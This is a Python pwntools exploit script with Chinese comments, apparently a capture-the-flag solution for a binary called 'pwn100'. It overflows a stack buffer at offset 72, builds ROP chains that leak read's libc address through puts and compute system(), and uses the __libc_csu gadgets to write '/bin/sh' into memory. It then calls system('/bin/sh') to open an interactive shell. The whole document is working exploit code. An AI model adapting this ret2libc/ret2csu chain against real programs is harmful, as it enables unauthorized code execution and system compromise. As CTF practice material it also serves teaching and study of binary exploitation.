from pwn import *
context.log_level = 'error' 

elf = ELF('./pwn100')
p = process('./pwn100')

#关键地址，通过objdump/readelf/ROPgadget查询
pop_rdi = 0x400763
puts_plt = 0x400500
read_got = 0x601028
entry_addr = 0x400550
binsh_addr = 0x601038
csu_end_addr = 0x40075a
csu_front_addr = 0x400740

#泄露read地址
#溢出偏移72=缓冲区64字节（0x40）+8字节saved rbp
payload = b'A' * 72
payload += p64(pop_rdi) + p64(read_got) + p64(puts_plt)
payload += p64(entry_addr)
#程序内读取函数0x40063d循环200次，每次读1字节，因此payload补到200字节
payload = payload.ljust(200, b'B')
p.send(payload)
raw = p.recv(timeout=3)
#程序先输出bye~，再输出puts(read_got)的结果
leak_bytes = raw.split(b'bye~\n', 1)[1].strip()
read_addr = u64(leak_bytes.ljust(8, b'\x00'))
log.success('read leaked: ' + hex(read_addr))
#libc路径
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
#泄露的read地址-libc中read偏移=基址
libc_base = read_addr - libc.symbols['read']   
system_addr = libc_base + libc.symbols['system']
log.success('system: ' + hex(system_addr))

#用csu调用read(0, binsh_addr, 8)
payload = b'A' * 72
#腾出6个字节
payload += p64(csu_end_addr)
#rbx=0,rbp=1使call后rbx+1==rbp，跳过循环，继续执行add rsp和尾部pop序列；r12=read_got，call[r12+rbx*8]，间接调用read
payload += p64(0) + p64(1) + p64(read_got)
#r13（rdx）=8（read第三个参数：长度）；r14（rsi）=binsh_addr（read第二个参数：缓冲区地址）；r15（rdi）=0（read第一个参数stdin）
payload += p64(8) + p64(binsh_addr) + p64(0)
#实际上调用了前面设置的read函数
payload += p64(csu_front_addr)
#跳过csu中部call之后到尾部之间的0x38字节（add rsp~6个pop）
payload += b'A' * 0x38
#程序重新从入口开始执行
payload += p64(entry_addr)
payload = payload.ljust(200, b'B')
p.send(payload)
#将/bin/sh写入binsh_addr
p.send(b'/bin/sh\x00')      
p.recvuntil(b'bye~')

#调用system("/bin/sh")
#pop_rdi把binsh_addr放入rdi，跳到system
payload = b'A' * 72
payload += p64(pop_rdi) + p64(binsh_addr) + p64(system_addr)
payload = payload.ljust(200, b'B')

p.send(payload)
p.interactive()